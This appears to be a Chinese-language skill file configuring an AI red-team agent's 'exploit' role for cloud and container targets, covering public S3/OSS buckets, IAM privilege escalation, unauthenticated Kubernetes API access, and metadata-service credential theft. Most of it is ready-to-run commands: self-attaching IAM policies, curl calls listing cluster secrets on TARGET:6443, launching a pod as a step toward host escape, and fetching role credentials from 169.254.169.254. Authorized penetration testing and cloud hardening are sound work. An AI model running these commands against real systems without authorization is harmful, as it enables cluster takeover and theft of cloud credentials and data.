---
name: cloud-attack-surface
description: 云与容器攻击面：S3/OSS 桶、IAM 权限、Kubernetes 未授权、云服务配置错误与云上横向
whenToUse: 目标上云（AWS/Azure/GCP/阿里云/腾讯云），或发现 K8s、对象存储、云服务管理端口
role: exploit
enabled: true
---

# 云与容器攻击面（对象存储 / IAM / K8s）

云目标最容易被忽略的得分点：**配置错误**（公开桶、弱 IAM、未授权 K8s API）
不需要漏洞利用，连上就是权限。先画云资产面，再按服务打。

## 一、对象存储（S3 / OSS / GCS）

```bash
# 1) 探测公开桶：从子域/JS/文档里收集桶名，批量验证公开可读
#    AWS：aws cli 直接 HEAD
aws s3api head-bucket --bucket <bucket> 2>&1
#    阿里云/腾讯云：对应 CLI（ossutil / coscmd）
ossutil ls oss://<bucket> --public-read 2>&1

# 2) 已知域名反查桶：URL 形式 oss-<region>.aliyuncs.com 反推桶名
#    配合字典：公司名+常见后缀（backup、test、log、private、archive）

# 3) 公开桶内找敏感文件：备份、配置、密钥、数据库导出
#    用 S3Scanner（rclone/aws cli 包装）批量列公开桶
s3scan --domain TARGET.com
```

**判据**：能列桶（`ListBucket`）= 信息泄露；能读对象 = `db-credential`/`data-leak` 级别。

## 二、IAM 与云权限

```bash
# 1) 拿到云凭证后先枚举权限（云上的 sudo -l）
aws sts get-caller-identity
aws iam list-attached-role-policies --role-name <role>
aws iam list-attached-role-policies --role-name <role> --query 'PolicyList[].PolicyArn'

# 2) 找提权路径：当前身份能 attach 的权限
aws iam put-role-policy / aws iam attach-role-policy   # 有权限即可自提
# 常见：EC2 角色 → 实例元数据服务拿凭证 → 用该凭证枚举/横向

# 3) 枚举-iam / cloudfox：自动找云上攻击路径
enumerate-iam --profile <profile>    # 分析 IAM 策略找可提权路径
cloudfox aws enumerate --profile <profile>
```

## 三、Kubernetes 未授权与攻击面

```bash
# 1) API Server 未授权（6443/8443）：无需凭证直接操作集群
curl -sk https://TARGET:6443/apis | jq '.groups[].name'      # 列出全部 API 组
curl -sk https://TARGET:6443/api/v1/namespaces | jq -r '.items[].metadata.name'
# 能 list pods/secrets 即未授权；能 create pod 直接起特权容器

# 2) kubectl 未授权利用（拿到 kubeconfig 或匿名可访问时）
kubectl get pods -A                    # 全命名空间
kubectl get secrets -A               # 集群密钥全量
kubectl run hack --image=alpine --restart=Never --command -- sh   # 创建 pod

# 3) kube-hunter 自动发现 K8s 攻击面（在能访问集群的机器上跑）
kube-hunter --remote TARGET:6443
kube-bench                               # CIS 基线检查，找配置弱点
```

**K8s 提权链**：未授权 API → 创建特权 pod → 挂载宿主磁盘/宿主 PID → 逃逸到宿主
（容器逃逸细节见 `privesc-playbook` 的容器节）。

## 四、云服务配置错误类

```bash
# 1) 管理端口暴露：云服务的 Console/管理 API 是否公网可达
#    例：ES 6.x 未鉴权、Redis 云版未开白名单、数据库管理端口直连

# 2) 云函数/无服务器：函数代码与触发器泄露（从 JS/文档/源码仓库找函数名）
#    Lambda：aws lambda list-functions 看有无可读代码

# 3) 元数据服务：EC2/容器内访问 169.254.169.254 拿角色凭证
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
#    这是云上横向的钥匙：拿到角色凭证 → 用该角色权限继续打
```

## 五、验证与落库

- 每个云资源命中落 `redteam_finding`：category=`cloud-<type>`（bucket/iam/k8s/metadata），
  evidence 附资源标识（桶名、角色名、API 路径）与验证命令。
- **凭证不进库**：云凭证只做即时利用，明文不落报告；需要引用时写「已获取，已脱敏」。
- 云上操作注意**审计日志**：所有云 API 调用都会留痕，测试结束后按授权范围清理。

## 参考

- S3 扫描：<https://github.com/initptr/s3scan> · IAM 分析：<https://github.com/initptr/enumerate-iam>
- 云攻击路径：<https://github.com/BishopFox/cloudfox>
- K8s：<https://github.com/aquasecurity/kube-hunter> · <https://github.com/aquasecurity/kube-bench>
- 对象存储公开检查：<https://github.com/portwind/S3Scanner>（思路参考）
